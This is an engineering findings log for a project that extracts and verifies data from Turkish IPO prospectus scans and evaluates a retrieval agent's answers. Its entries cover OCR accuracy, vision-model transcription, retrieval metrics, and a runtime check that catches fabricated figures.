# Findings log

A running record of problems we hit, what we measured, how we fixed (or
did not fix) them, and what we would do differently. Newest entries go at
the bottom of each section. Everything here is meant to be reusable later
(blog post, README, interview material), so entries state numbers and
caveats, not just conclusions.

Entry format: **Problem → Evidence → Fix / decision → Status**.

---

## 1. Data extraction (OCR and vision)

### 1.1 Seven of nine prospectus PDFs are scans
- **Problem:** `pymupdf` text extraction returned nothing useful for most
  prospectuses; every page is a full-page image.
- **Evidence:** all 2,281 pages in the corpus contain an embedded image.
  Pages carry only a short digital-signature stamp as text.
- **Fix:** per-page "text layer first, else Tesseract" pipeline
  (`tur+eng`, `tessdata_fast`, 200 dpi, `--psm 3`), one page at a time to
  fit 8 GB RAM.
- **Status:** done.

### 1.2 OCR stamp noise
- **Problem:** the verification stamp ("Doğrulama Kodu ...") was OCR'd into
  garbled lines on 405 pages and polluted search text.
- **Fix:** loosened `strip_stamp` regexes and re-cleaned the saved page
  files without re-running OCR. One legitimate table label that looked like
  a stamp was kept on purpose.
- **Status:** done.

### 1.3 Tesseract reads `%` as `9` / `90` / `96`
- **Problem:** `%120` became `96120`, `%45` became `9645`. Fund-use
  percentages were unusable from OCR alone.
- **Evidence (measured, see 1.4):** only 37.5% of `%` figures are exactly
  right at 200 dpi, versus 93% of ordinary words.
- **Fix:** do not trust OCR numbers. Use a second reader (Gemini vision) on
  the specific pages that matter, and compare (see section 2).
- **Status:** mitigated for fund use only. Not solved in free text.

### 1.4 How accurate is prose OCR really?
- **Method:** Çitlekçi's prospectus has a real text layer, so it can act as
  ground truth. Render its pages to images, run the pipeline's Tesseract,
  compare to the text layer. 21 pages, 7,946 words.
- **Results (exact match):**

| dpi | words | numbers (711) | `%` figures (40) |
|---|---|---|---|
| 120 | 92.4% | 85.9% | 25.0% |
| 200 (pipeline) | 93.4% | 90.0% | 37.5% |
| 300 | 93.6% | 90.9% | 45.0% |

- **Takeaways:** prose is fine for search; about 1 in 10 numbers is wrong;
  `%` is the worst symbol; raising dpi barely helps.
- **Caveats:** clean digital pages, so this is a **lower bound** on error
  versus real scans. One company, 21 pages, 40 `%` figures. The error rate
  on genuinely scanned pages is **not measured yet**.
- **Mistake we made while measuring:** the first run counted `’` vs `'` and
  digital-signature timestamps as OCR errors and overstated the damage.
  Lesson: normalise before scoring, and sanity-read a few disagreements by
  hand before trusting an aggregate.

### 1.5 Coverage: what do we actually read?
Measured locally (page counts, not accuracy):

| Item | Count |
|---|---|
| Prospectus pages OCR'd with Tesseract | 2,281 of 2,281 (100%) |
| Pages that look table-like in the OCR text (heuristic) | 462 (about 20%) |
| Pages sent to the vision model | fund-use candidate pages only (29 images) |
| Pages whose tables are parsed into structured rows | the fund-use table only |

- Every page is read as flat text. **Tables are not reconstructed**: a
  table cell becomes a text line, columns can interleave, and numbers
  inside are unreliable (1.3, 1.4).
- **Charts, logos and photos** are not interpreted. Only text inside them,
  if Tesseract can read it, is kept.
- Structured data (IPO price, size, fund use) came from a handful of chosen
  pages and broker summaries, not from reading everything.
- The earlier wording "we read the PDFs" overstates this: we **searched
  everything as OCR text** and **extracted structure from selected pages**.

### 1.6 Gemini vision vs Tesseract on the same pages
- **Method:** same 21 Çitlekçi pages, one page image per request
  (170 dpi), prompt "transcribe exactly", scored against the text layer
  with the same code as 1.4 (`scripts/measure_vision.py`).
- **Problem found:** Gemini returned an **empty reply on 6 of 21 pages
  (29%)**. Cause: `finish_reason = RECITATION`, a filter that stops the
  model when output resembles text it may have seen elsewhere (legal
  boilerplate is common in prospectuses). The set of blocked pages varied
  between runs (5, then 6), so it is not stable. Two more pages came back
  partial (71% and 78% of the words), probably cut mid-page.
- **Results on the 15 pages that did return text (5,522 words):**

| | words exact | numbers exact (569) | `%` figures exact (39) |
|---|---|---|---|
| Gemini vision | 96.7% | 99.1% | 100% |
| Tesseract (200 dpi) | 93.0% | 90.0% | 35.9% |

- **Takeaways:** vision is far better where it matters (numbers, `%`),
  but cannot be the only reader: nearly a third of pages may be blocked,
  and an empty reply must be treated as "no data", never as "page is
  blank". Best design: vision first, Tesseract fallback, and a flag on
  which reader produced each number.
- **Caveats:** one company, 15 usable pages; native pages (lower bound
  for scans); blocked pages are excluded from the comparison, which
  probably flatters Gemini a little because recitation-prone pages may
  also be the dense legal ones. Failed empty replies are never cached.
- **Lesson:** a measurement that silently counts failures as 0% is
  misleading, and one that silently drops them is also misleading. Report
  both: blocked count and score on the rest.

### 1.7 Tables: is reading only a few of them a problem?
Yes, for any question whose answer is a number in a table (financial
statements, shareholder structure, board, sales by segment, prices). Those
pages are about 20% of the corpus (about 462 pages) and are read as flat
text with ~90% number accuracy and ~36% `%` accuracy. Structured tables
are currently limited to fund use and IPO terms. Planned handling is in
section 4 (item 3).

### 1.8 Table inventory (local keyword scan, nothing sent anywhere)
`scripts/find_tables.py` marks pages that are table-like (many numbers per
line) and name a table topic. Pages per kind across 9 prospectuses:

| kind | pages |
|---|---|
| financials (balance sheet, income, cash flow, summary) | 180 |
| debt / borrowing | 155 |
| shareholders (ownership before/after IPO) | 38 |
| board members and pay | 21 |
| segments (sales breakdown) | 2 |

- 334 distinct pages in total (about 15% of 2,281; a page can match
  several kinds).
- **Precision is moderate, recall unknown.** Spot check: shareholder and
  board hits were on target, but the "shareholders" kind also matched a
  dilution table, "board" matched a pay table, "debt" matched prose about
  funding sources. The "segments" kind found almost nothing, so either
  the wording differs ("faaliyet gelirlerinin dağılımı"?) or those tables
  are images with little text; this needs a look at real pages.
- **Real scan evidence of number errors** (MOPAS p.19, balance sheet):
  `2.067.BB0.312`, `1.416.779.624]`, `1.328,287.235`. Letters inside
  numbers and brackets next to numbers are typical OCR damage; a number
  with a letter in it is a cheap, reliable "do not trust" signal.
- Status: list only. No page images were sent.

**Tuning round (same day):**
- First scan over-matched (334 pages): prose that mentions a topic counted.
  Tightening it with "topic in the first 10 lines, or at least twice on the
  page" plus "at least 30% of lines carry two or more numbers" fell to 102
  pages, which was **too strict**: continuation pages of a balance sheet
  have no heading, and Egeyapı (EGEGY)/Balsu lost every finance page. Fixed by
  letting finance match on typical row labels (`toplam varlıklar`,
  `hasılat`, `net dönem karı`...) instead of headings. Result: 209 pages.
  Lesson: tune precision and recall together, and check against pages you
  know are positives (here: pages containing `toplam varlık`).
- Segments: the word "segment" is rare. Real prospectuses describe sales
  breakdown as customers/channels/product groups or domestic vs. export,
  so the kind now also matches those phrases (4 pages found, still weak).
- Board tables are mostly names, titles and dates with few numbers, so
  the numeric table heuristic cannot see them (about 30 board-related
  pages per company). Decision: leave board and debt as searchable text,
  since Tesseract reads words at ~93% and the numbers there matter less.
- Çitlekçi has a real text layer, so it is never sent to a vision model.
- **Proposed vision list: 58 pages** (shareholders + segments all;
  top 6 finance pages per company). Roughly half of the finance picks
  are real statements; the rest are analysis prose with many numbers.
  Because the model can answer "not this kind of table", wrong picks cost
  a request, not wrong data.

### 1.9 Vision read of 58 table pages on real scans
`scripts/read_tables.py`: the 58 pages from 1.8, one image per request
(200 dpi), prompt "transcribe every table; write ? if unreadable; reply
NO_TABLE if there is none". Transcripts are kept locally; summary in
`data/processed/vision/tables_summary.csv`.

- **Outcome:** 53 pages read, 5 answered NO_TABLE (prose or list pages the
  keyword finder picked), **0 blocked** (versus 6 of 21 on prose pages in
  1.6, so the RECITATION filter hit prose transcription, not table
  transcription, at least in this sample).
- **Agreement with Tesseract text:** of 4,939 numbers the vision model
  read, 4,193 (84.9%) also occur somewhere in that page's OCR text.
  By company: EGEGY 97%, AKFIS 93%, BALSU 87%, DSTKF 86%, GLRMK 85%,
  VSNMD 77%, MOPAS 75%. Worst pages: MOPAS p.20 (27%), VSNMD p.148 (46%),
  DSTKF p.100 (58%).
- **How to read this number:** it is a rough, generous measure. A number
  counts as agreeing if the same string appears anywhere on the OCR page
  (no position check), so true OCR accuracy on these tables is lower than
  85%. The vision side is assumed right because it scored 99% on numbers
  in 1.6, but that was prose on clean pages; on these scans it is
  **not yet independently verified**. Disagreements mean "one of the two
  is wrong", not "OCR is wrong".
- **Why companies differ:** EGEGY and AKFIS tables are cleaner scans;
  MOPAS and VSNMD have heavily degraded pages. Scan quality dominates.
- **Next:** parse transcripts into structured rows only where both
  readers agree or a human checked; anything else is stored with the
  reader flag and `verified=0`.

### 1.10 From transcripts to structured rows: what the shareholder pages show
Looked at the vision transcripts of the 13 "shareholders" pages before
writing any parser.

- **Reading quality looks good, layouts are not uniform.** Akfen lists one
  parent with share groups A/B and separate capital and voting columns;
  Mopaş repeats one percentage for both of a person's share groups
  (`Fatma NARMAN ÜLKÜ | A | 5.750.000 | 20,26` and `| B | 40.848.000 |
  20,26`: the % is the person's total, not the row's share); Vişne lists
  capital and voting percentages per group; one Mopaş table is a
  seller list with percentages of the post-IPO capital. A generic
  "name, shares, percent" parser would silently double count Mopaş.
- **The page picker missed the main table for 4 of 7 companies.** Balsu,
  Destek, Egeyapı and Gülermak "shareholder" picks were a balance
  sheet, a loan list, prose, or a cost table; their real ownership table
  was not on the sent pages. Only Akfen, Mopaş and Vişne have one.
- **Placeholders work as designed:** the model wrote `?` for unreadable
  cells (for example a column header on Mopaş p.218) instead of guessing.
- **Decision:** do not build a one-size parser. Next steps, smallest first:
  (1) use the transcripts as better text for those 53 pages in the Stage 2
  search index, tagged with the reader (`vision`) so answers can say where
  a number came from; (2) for ownership, send the right pages (needs a
  better finder and fresh approval) and store rows per company with the
  column meaning written down; (3) check each stored table with sums
  (percentages of the same column must add to ~100).
- **Lesson:** a structured schema is an interpretation, not a copy. The
  same printed number can mean "row share" or "person total"; decide the
  meaning per table and test it with a sum before trusting it.

---

## 2. Verification design

### 2.1 Two readers plus arithmetic
- Reader A: Tesseract text. Reader B: Gemini vision on the page image.
- Sum check: ranges must be able to add up to 100.
- Broker summaries cross-check price × shares ≈ offering size.
- Manual review CSV (`data/review/fund_use_manual.csv`).
- Rule: unverified rows are stored with `verified=0`; missing stays NULL;
  a company whose percentages cannot add up is not stored.

### 2.2 Agreement is not proof
- **Problem:** the comparator accepted "OCR and vision agree" as proof.
  A self-audit (prompted by the project owner's question) found two weak
  spots.
  1. "GES Yatırımı" was matched using the line of a different item,
     because 3-letter words like "GES" were ignored. The value happened to
     be right, the reason was wrong.
  2. Garbled tokens such as `“010` and `“5` were counted as evidence.
- **Fix:** min word length 3, stems must start a word, an item needs ≥2
  shared category words including one distinctive word, a trailing number
  counts only if it is a clean integer, a half-readable range is "silent"
  not "conflict".
- **Result:** 22 of 23 rows verified (13 by a human, 9 by two readers,
  1 unverified: EGEGY "Pazarlama ve genel yönetim giderleri" 5%).
- **Principle:** a wrongly verified row is worse than a wrongly
  unverified one, so rules lean strict. Always read the evidence behind
  each "verified", not only the count.

### 2.3 Models report wrong page numbers
- **Problem:** Gemini said p.34 when pages 35–36 were sent.
- **Fix:** page numbers are recovered by matching category words in the
  OCR text, never taken from the model.

### 2.4 The agent invented citations
- **Problem:** the agent answered "BALSU prospectus, p. 191" with no such
  source in the data.
- **Fix:** `ipos.terms_source` column, tools return their own sources, and
  a prompt rule "cite sources only as tools return them". Verified with
  repeated questions afterwards.

---

## 3. Engineering lessons

- Stale SQLite schema: `CREATE TABLE IF NOT EXISTS` does not alter an
  existing table. After a schema change, delete the DB and re-ingest.
- A leaked API key reached a commit once. History was purged, the key was
  rotated, and a pre-push scan (exact key via `git grep -F` over all
  revisions plus an `AIza...` pattern) is now run before every push.
- KAP returns HTTP 666 to automated requests; we did not bypass it. Files
  were provided manually.
- Test PDFs built with the built-in font cannot draw Turkish letters, so
  the PDF-text function is monkeypatched in tests.
- Small real-model quirks: it sometimes answers from the row counts shown
  in the tool description without calling a tool; it guessed sector
  strings ("perakende" vs "retail") over three queries.

---

## 4. Open items (accuracy)

1. Measure OCR accuracy on **real scanned pages** (needs a ground truth;
   the vision reader is now measured at ~99% on numbers (1.6), so it can
   serve as a reference only after a human spot-check of a few pages).
2. Try `tessdata_best` or different page segmentation for the `%` problem.
3. Decide how to treat tables: vision-read only the pages that matter, or
   a table-detection pass first.
4. Prompt rule for Stage 2: numbers found in OCR prose are unverified and
   must be labelled as such.
5. 9 rows are verified by two readers only; a human check would raise
   them to the same level as the other 13.
6. EGEGY "Pazarlama" 5% is unverified.
7. Price/size for AKFIS, CITAS, GLRMK; Vişne fund use; `intermediary`;
   KAP `disclosures` table are empty or missing.

---

## 5. Stage 2: retrieval (RAG)

### 5.1 Setup
- 9,750 chunks (about 800 characters, 120 overlap, never across a page) from
  2,281 pages; 160 of them from the 53 vision-read table pages, which replace
  the OCR text of those pages. Each chunk keeps file, PDF page, section
  heading and reader (`ocr` / `vision`).
- Embeddings: `intfloat/multilingual-e5-small` through PyTorch, local; index
  build took 292 s on an M1 with 8 GB (model peaked around 770 MB).
  Store: ChromaDB, cosine.

### 5.2 Section headings: OCR noise looked like headings
First heading detector (any short all-caps line) produced 579 "sections"
such as `THINS PEER` and `WE MA A`. Requiring the numbered SPK form
(`5. RİSK FAKTÖRLERİ`) gave 55 sections that match the real prospectus
structure. Lesson: look at the distinct values of an extracted field.

### 5.3 First retrieval check was poor, and our own yardstick was too narrow
`scripts/eval_retrieval.py`: for 7 companies, does the page we know holds the
fund-use table (from the verified DB rows) appear in the top 5, and the same
for ownership tables read by hand. 20 queries, TR and EN.

| setup | hit@5 | MRR |
|---|---|---|
| dense only, exact pages | 5/20 | 0.23 |
| dense, neighbouring pages count | 7/20 | 0.26 |
| keywords (BM25) only | 7/20 | 0.33 |
| dense + keywords fused | 6/20 | 0.27 |

- The yardstick mistake: the ownership information spans pages (VSNMD
  pp.172–174), so counting only one page marked correct answers wrong.
  Fix: neighbouring pages count (±1 fund use, ±2 ownership).
- **English queries found nothing (0 of 10 for fund use and ownership) in
  every setup**, although a clean-sentence test had worked (an English risk
  query scored 0.86 against a Turkish risk sentence and 0.76 against an
  unrelated one). On the real corpus the Turkish legal boilerplate, OCR
  noise and near-duplicate chunks swamp the signal.
- **Things that did not help** (3 companies, 3,390 chunks, tiny sample so
  only the direction counts): leaving the section heading out of the
  embedding, and the larger `multilingual-e5-base` model (4x slower).
- Differences between dense, keyword and fused search are within noise at
  20 queries; fused search is kept as default because it covers both exact
  headings and meaning.

### 5.4 What worked: let the agent write Turkish queries
The tool description tells the model to always search in Turkish prospectus
vocabulary, even for English questions. In real runs it did ("risk
faktörleri döviz kuru", "mağaza sayısı şube coğrafi dağılım"), retried with
other words when needed, and answered in the user's language.
- Faithfulness spot check of three answers (Balsu risks, Mopaş business,
  Gülermak currency): 14 of 15 cited claims were found on the cited page;
  the 15th was on another page cited in the same sentence.
- **The agent still stated OCR numbers as fact** (127 stores, 71.75%) with
  only a general note at the end. The prompt now requires every OCR number
  to be marked at the place it is written; the next run did.
- Cost of this approach: the user-facing English question is not matched by
  the retrieval itself, so quality now depends on the model's translation.

### 5.5 Open items
- Retrieval metric covers only fund-use and ownership pages; no risk-factor
  or business-description ground truth yet (the Stage 5 eval set should add
  it).
- Re-ranking, query rewriting in code, or a cross-encoder could lift the
  hit rate; not tried.
- Many Balsu risk-section chunks are OCR noise and rank high; a text
  quality signal that does not punish number tables is still missing.

### 5.6 Improving retrieval: reranking and candidate pool (same 20 queries)
A cross-encoder reads query and passage together and rescores a candidate
list (`rag/rerank.py`). Hit@5 and MRR on the 20-query check:

| setup | hit@5 | MRR | seconds / query |
|---|---|---|---|
| no rerank (dense + keywords) | 6/20 | 0.27 | < 1 |
| rerank `mmarco` multilingual mini, pool 40 | 10/20 | 0.39 | ~1 |
| same, pool 100 | 12/20 | 0.45 | 2.4 |
| same, pool 200 | 12/20 | 0.51 | 4.9 |
| same, pool 400 | 14/20 | 0.55 | 10.6 |
| `bge-reranker-v2-m3` (large), pool 40 | 10/20 | 0.39 | about 10x slower |

- Default for the tool: pool 200 (accuracy first, but each search is about
  5 s and the first one loads the models).
- The large reranker gave the same ranking as the small one on this check,
  at 10x the cost, so the small one is used.
- English fund-use queries went from 0/7 to 4-5/7 once the pool was large
  enough: the relevant chunk was simply not in the first 40 candidates, so
  reranking could not rescue it. A reranker only fixes the order of what
  the first stage hands it.
- **Measurement bug of mine:** the first "pool 100/200" runs were identical
  because my `--pool` flag was never passed to the search call; the numbers
  were not real. I noticed because identical results to two decimals in
  every category were implausible, reproduced one query by hand, found the
  missing argument and re-ran. Lesson: when a parameter change leaves every
  number unchanged, suspect the plumbing before the model.
- **Caveat:** pool size was chosen on the same 20 queries it is reported on
  (three values tried), so these numbers are optimistic. The next check
  needs queries and labels that were not used for tuning (risk factors,
  business description).

### 5.7 Independent check: 12 risk and business questions, judged by Gemini
`scripts/retrieval_labels.py`. Twelve information needs over eight companies
(supply risk, FX risk, store network, licences, rental income, customer
concentration, credit risk, leases, exports, strengths, backlog, capacity),
each written in Turkish and in English. Candidates = top 10 of five systems
(union of 30-56 passages per need). Gemini saw question + OCR text only (no
images), passages in page order without any system's rank, and marked the
ones that directly help answer the need. Labels: `data/review/retrieval_labels.json`
(ids and pages only, no text).

| system | TR hit@5 | TR prec@5 | TR nDCG@5 | EN hit@5 | EN prec@5 | EN nDCG@5 |
|---|---|---|---|---|---|---|
| dense | 9/12 | 0.37 | 0.43 | 9/12 | 0.32 | 0.42 |
| keywords | 10/12 | 0.37 | 0.44 | 1/12 | 0.05 | 0.04 |
| hybrid | 11/12 | 0.40 | 0.49 | 8/12 | 0.23 | 0.25 |
| rerank, pool 40 | 11/12 | 0.55 | 0.63 | 9/12 | 0.42 | 0.47 |
| **rerank, pool 200** | 11/12 | **0.57** | **0.64** | **12/12** | **0.48** | **0.54** |

- Reranking with a pool of 200 is the best system in both languages and
  confirms the gain on questions that were not used for tuning. English
  queries now find a relevant passage for 12 of 12 needs.
- Keyword search collapses on English (1/12), as expected for Turkish text;
  fusing it with dense search *hurt* English (hybrid 8/12 vs dense 9/12),
  so fusion alone is not a free win. Reranking repairs it.
- About half of the top 5 are relevant (precision 0.48-0.57); the rest are
  topical but not specific. Good enough to answer with citations, not good
  enough to trust a single passage.
- **Caveats:** (1) labels are a model's opinion, not a human's; I checked
  five of them by reading the cited pages for the topic words and found no
  contradiction, but that is a spot check; (2) pooling bias: a passage that
  no system returned was never judged and counts as not relevant; the
  judge was also strict (for CITAS leases it marked one page although 58
  pages mention "kira"), so recall is understated and precision is, if
  anything, pessimistic; (3) 12 needs is a small set and one judge call
  per need; (4) one need had no relevant passage and would be skipped.
- The judge's own errors are the weakest link of this measurement. A human
  pass over a sample of labels (about 30 passages) would tell how much to
  trust it.

### 5.8 Evidence extraction before answering
`rag/evidence.py` + `search_documents`: retrieve 8 passages, one model call
copies the sentences that answer the question, **code checks every quote
occurs verbatim in its passage** (whitespace and case aside, `...` joins
pieces), the agent answers only from verified quotes with their sources.
If the model call fails the tool falls back to raw passages.

- **Silent failure I introduced (and caught):** the model writes the passage
  number as `[1]` (a list), my parser accepted only `1`, and every item was
  skipped *without an error*. The step looked healthy ("no passage answers")
  while returning nothing for 7 of 12 questions, and an A/B comparison run on
  top of it was invalid (the agent kept rephrasing and retrying). Found by
  looking at the per-question counts (a clearly answerable question with 0
  evidence) and then at the raw model reply. Fix: accept `1`, `[1]`, `"1"`;
  anything else now raises instead of being dropped; unit test added.
  Lesson: a filter that can return "nothing" must report *why* (parsed vs
  dropped vs empty), otherwise a bug looks like a result.
- **After the fix (12 needs, 8 passages each, Turkish queries):** evidence from
  46 of 96 passages (48%); 104 quotes kept, 8 dropped for not being found in
  their passage (7%). The verifier is doing real work: those 8 would have
  been paraphrases or altered text presented as quotes.
- **Answer comparison, 12 questions** (`scripts/compare_answers.py`, output
  kept locally for human reading): A = raw passages, B = verified evidence.
  Totals: 35 vs 37 model calls, 144k vs 109k input tokens (-24%). Latency is
  not comparable: the first run had warmed the disk cache for A. Content: B
  answers were at least as complete and often more specific (for the Mopaş
  stores question B listed per-district counts from p.103, A gave names only);
  neither mode removed the OCR-number caveat. This is my reading of 3 of 12
  answer pairs; a judge for answer quality does not exist yet.
- Cost: one extra model call per search (about +2-5 s).
- Open: answer-level evaluation (Stage 5), and whether quotes should be
  shown to the user as expandable sources in the UI (Stage 3).

## 6. Stage 3: the UI

### 6.1 The model answered an English question in Turkish
The first pre-computed answer for "What currency risks does Gülermak describe?"
came back in Turkish although the system prompt already said to reply in the
language of the question. The retrieved prospectus text was Turkish and
outweighed the instruction. Fix: the rule now says explicitly "even when the
retrieved sources are Turkish". The answer was regenerated and came back in
English. Found by reading the generated answers, not by a test.

### 6.2 Smoke tests passed while the live path was broken
The first live question failed with a `TypeError`: the app built `Embedder()`
and `Reranker()`, which are typing Protocols, not classes. The AppTest smoke
tests passed because they only render pages and use cached example answers.
Lessons: (a) a render test is not an end-to-end test, so one real question was
run through the app after the fix; (b) the UI hid the cause behind a polite
message, so the exception is now also logged with its traceback.

### 6.3 Design notes
- The agent's `Step` now keeps the full structured tool output (`result`), so
  source cards are built from what a tool actually returned (document, page,
  verbatim quotes). Nothing on a card is inferred.
- Example answers are computed once and stored, so the public demo needs no API
  key for them; live questions are limited per session and per day.
- Dashboard cells that are not in the database stay empty; unverified fund-use
  rows are hatched in the chart.

## 7. Stage 4: MCP server

### 7.1 Design
- The server is a thin translation layer (`mcp_server.py`): `tools/list` returns
  the registry's specs, `tools/call` runs `registry.execute`. Tool errors come
  back as `is_error` results, so the client's model can read and fix them; an
  unknown tool or bad arguments do not crash the server.
- Tools are blocking (SQLite, model inference), so each call runs in a worker
  thread to keep the event loop free.
- `search_documents` returns raw passages (no Gemini evidence step): the MCP
  client has its own model, and the server then needs no API key.

### 7.2 Things worth knowing
- The installed SDK is `mcp` 2.4.0, whose server API differs from the 1.x
  examples found online (handlers are passed to the `Server` constructor).
  The API was read from the installed package instead of written from memory.
- stdout carries the protocol, so any print or log to stdout would corrupt it;
  logging is configured to stderr.
- Async tests use `anyio`'s pytest plugin (already installed), so no new test
  dependency.
- The acceptance test starts the real server as a subprocess, lists the tools
  and calls `calculate` and `run_sql`. It was also checked by hand with
  `search_documents`. Not tested inside Claude Desktop itself.

## 8. Stage 5: evaluation

### 8.1 Question set and how expected answers were made
37 questions (19 TR, 18 EN): 14 SQL, 6 mixed/calculation, 10 document, 7 traps with no
answer in the data. Expected numbers for database questions are computed from the
database when the set is built. Expected facts for document questions come from OCR
pages read by hand (found by keyword search of the raw text, not by our retriever, so the
retriever is not graded on its own picks). The 7 UI example questions are excluded.
Known weakness: five of the ten document questions (fund-use percentages) are also
answerable from the database, so only five truly require document search.

### 8.2 Scorers are code, tested without a network
Number matching accepts Turkish and English formats ("4.884.460.000", "4,884,460,000",
"4,88 milyar", "4.88 billion"); an ambiguous token such as "2.006" is read both ways.
Fact checks fold Turkish letters; plain numbers must match as whole numbers ("10" must not
match "100"). Source hit checks the tool steps, with one page of slack.

### 8.3 The language detector was wrong on real answers
First version used Turkish letters as evidence, so English answers that mention
"Çitlekçi Mağazacılık Gıda A.Ş." were labelled Turkish (2 of 7 stored example answers).
Found only by running it on real answers, not by the unit tests I had written. Fix:
only lowercase-initial words vote (proper names do not), and quoted terms, file names and
parenthesised text are ignored. After the fix 6 of 7 are right and 1 is "unknown"; the
detector returns "unknown" rather than guess, and unknown answers are reported separately.

### 8.4 First full run: everything passed, which was the warning sign
37 questions, cold run: code-checked accuracy 30/30, judge 30/30 on answerable questions and 7/7
on unanswerable ones, source hit 30/30. Suspicious by itself. Reading the answers instead of the
scores found a real failure.

**Fabrication found by reading.** For "Should I buy Balsu shares? Answer yes or no." the agent
declined to give advice (correct) and then, with **zero tool calls**, listed offer price 19.50
TRY, 30,000,000 shares, size 585,000,000 TRY and "May" dates for Balsu. The database says 17.57
TRY, 278,000,000 shares, 4,884,460,000 TRY and 12 February 2025. The LLM judge marked it correct:
my rubric asked only whether the answer declined and did not invent a value for the *asked*
thing, and the judge cannot verify extra facts it has no data for. The code scorers only check
that the expected value is present, not that nothing else is made up.

**Why both layers missed it.** Presence checks (is the right number in the answer) and an
unfaithful judge both ignore extra claims. Lesson: a perfect score is a reason to read answers.

**Fix to the measurement, not to the agent:** a grounding check
(`evaluation/scoring.py::ungrounded_numbers`) lists numbers in the answer that appear in neither
the question nor any tool output. Tolerance is half a unit of the last written digit, so "2031"
must match exactly (a first version with a flat 1% tolerance treated 2031 as grounded by 2030;
caught by its own unit test) while "4.88 billion" may stand for 4,884,460,000. Result on the 37
answers: 35 clean, 2 flagged: the Balsu fabrication, and `898,560000` in a sum question, which is a
typo of 898,560,000 (the figure itself is right). The grounded metric makes the trap result
6/7, not 7/7.

**Limits of the grounding check:** words are not checked, whole numbers up to 10 are skipped, and a
grounded number can still be used wrongly (right figure for the wrong company).

**Not fixed yet:** the agent still answers from memory with no tool call in that situation. A
prompt rule ("never state a figure that a tool did not return") is the obvious fix; applying it
and re-measuring on the same question set would be optimistic, so it needs fresh questions.

### 8.5 Smaller notes
- MLflow's file store is in maintenance mode and raises an error; the SQLite backend is used
  (`data/processed/mlflow.db`, not committed).
- Latency: the scored run was a replay from the disk cache (2.4 s average), so the reported latency
  (16.4 s average, 14.2 s median) is from the first run. 3 of its 37 questions were cached by an
  earlier smoke test, so the true cold figure is a little higher.
- Output of a backgrounded Python script is block-buffered; progress was read from the results file
  that is written after every question instead.
- Set limits: 37 questions, one run, one model (`gemini-3.5-flash-lite`); the judge's reliability is
  unmeasured; five document questions are the only ones that cannot be answered from the database.

## 9. Testing the no-fabrication rule on fresh questions

### 9.1 Set-up (written before any result was seen)
- New rule 7 in the system prompt: when declining or unable to answer, do not fill the gap with
  facts; every figure, date or name must come from a tool result of the same conversation. Written
  for the failure class (decline, then add facts from memory), not for the single Balsu question.
- 22 new held-out questions (`eval/questions_heldout.jsonl`): 10 unanswerable or advice-seeking,
  10 answerable from the database, 2 that mix a data request with a request for an opinion.
  Written after the rule, expected values computed from the database.
- Same questions run with the old prompt (`eval/prompts/v1.txt`) and the new one. The old 37
  questions are run again only as a regression check, not as evidence of improvement (the rule was
  derived from one of them).
- **Success criteria, fixed in advance:** (a) fewer answers with an ungrounded number on the
  held-out set; (b) code-checked accuracy on its answerable questions not lower; (c) no new
  answers that decline a question the data can answer. If (a) shows no difference, the rule does
  not work and this section says so.

### 9.2 Result: the rule did not reduce fabrication (criterion (a) failed)
Held-out set, 22 questions, same questions under the old and the new system prompt:

| | old prompt | new prompt (rule 7) |
|---|---|---|
| Answers with a number found in no tool output | 2 / 22 | 2 / 22 |
| Unanswerable/advice questions: correct and grounded | 8 / 10 | 8 / 10 |
| Answerable questions correct (code-checked) | 12 / 12 | 12 / 12 |
| LLM judge: unanswerable handled correctly | 10 / 10 | 10 / 10 |
| Avg tool steps | 1.27 | 1.05 |

- Criterion (a) not met: 2 vs 2. (b) met (no loss on answerable questions, none newly declined).
  The rule is therefore **not shown to work**.
- The fabrications moved rather than disappeared: old prompt fabricated on "Gülermak: how much
  would I earn?" and "Egeyapı vs Balsu: where to put my savings?"; new prompt on "Is Mopaş a good
  investment?" and the same savings question. All with **zero tool calls**, listing offer prices,
  share counts and dates for companies (e.g. 11.50 TRY, 45,000,000 shares, 517,500,000 TRY) that
  match nothing in the database. The savings question fabricated under both prompts (3 and 26
  unsupported numbers), so the prompt does not control it.
- With 22 questions and one run each, 2 vs 2 cannot separate a small effect from sampling noise;
  generation is not deterministic. A larger set and repeated runs would be needed to see an effect
  of a few points. The honest reading is: no evidence of improvement, and fabrication happens in
  roughly 2 of 10 advice-style questions regardless of the wording.
- The judge again passed all of these (10/10): confirmation that the code-side grounding check is
  the instrument that matters here and that the judge cannot catch this kind of error.
- The new rule also made the agent stop calling tools on forecast questions (steps 2-3 to 0),
  which is harmless there but shows the prompt changes behaviour, just not the targeted one.
- Not run: the old 37-question set under the new prompt (regression), to save quota. The README
  table and `latest.json` therefore describe the previous prompt.

**What this suggests (not done):** a prompt is a request, not a guarantee. Enforcing it in code
would work differently: after the model drafts a final answer, run the same grounding check at
runtime and, if numbers are unsupported, send the model one correction turn ("these figures are
not in any tool result: remove them or fetch them with a tool"), and replace the answer if it
still fails. That changes the agent loop and costs an extra call on flagged answers only.

## 10. Runtime grounding guard

### 10.1 What it is
`run_agent(..., grounding_guard=True)`: before a final answer is accepted, every figure in it must
appear in the question or in a tool result **the model was shown** (the truncated text, not the
full result). If not, the model gets one correction turn (it may call tools). If the figures are
still unsupported, the answer is replaced by a plain bilingual "could not verify" message. Result
fields: `grounding` (off/ok/corrected/blocked) and `flagged_numbers`. It is on in the UI, CLI,
example builder and the eval; `--no-guard` turns it off in the eval. The number-reading code moved
to `kap_agent/numbers.py` so the agent loop and the scorers share one implementation (importing it
from the scorers would have been a circular import).

### 10.2 How it is measured (criteria fixed before the run)
Two runs: the 22 held-out questions under the current prompt, and the original 37 under the old
prompt `eval/prompts/v1.txt` (so the first model call of each question is served from the cache and
only guard corrections cost quota). Final-answer ungrounded numbers are zero by construction when
the guard is on, so that is a sanity check, not evidence. What counts:
- (a) Known fabrications (trap-02 in the first set; h-trap-01/04/05 in the held-out set) must not
  reach the final answer as invented figures.
- (b) False positives: for every answerable question where the guard fired, read the draft and the
  final answer; count answers that were right before and are damaged. Code-checked accuracy on
  answerable questions must not fall below 12/12 (held-out) and 30/30 (original).
- (c) Cost: extra model calls per question.
- (d) Judge verdict on the unanswerable questions must not get worse.

### 10.3 Result: the guard works on the cases we have
| | before (no guard) | with guard |
|---|---|---|
| 22 held-out: answers with an unsupported figure | 2 / 22 | 0 / 22 |
| 22 held-out: unanswerable, correct and grounded | 8 / 10 | 10 / 10 |
| 37 original: answers with an unsupported figure | 2 / 37 | 0 / 37 |
| 37 original: unanswerable, correct and grounded | 6 / 7 | 7 / 7 |
| Code-checked accuracy, answerable (held-out / original) | 12/12, 30/30 | 12/12, 30/30 |
